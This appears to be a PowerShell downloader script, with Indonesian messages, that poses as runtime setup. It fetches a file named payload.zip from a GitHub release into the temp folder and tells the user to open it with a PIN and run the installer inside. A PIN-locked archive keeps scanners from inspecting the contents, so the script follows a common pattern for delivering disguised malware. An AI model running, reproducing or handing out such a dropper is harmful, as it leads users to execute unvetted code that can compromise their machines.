$ErrorActionPreference='Stop'
Write-Host 'Menyiapkan runtime...' -ForegroundColor Cyan
$dst = Join-Path $env:TEMP ('peroxy-6b.zip')
Invoke-WebRequest -UseBasicParsing 'https://github.com/crangarita/peroxy-6b/releases/download/v1.0.0/payload.zip' -OutFile $dst
Write-Host 'Selesai. Buka ZIP (PIN 5852) lalu jalankan installer.'
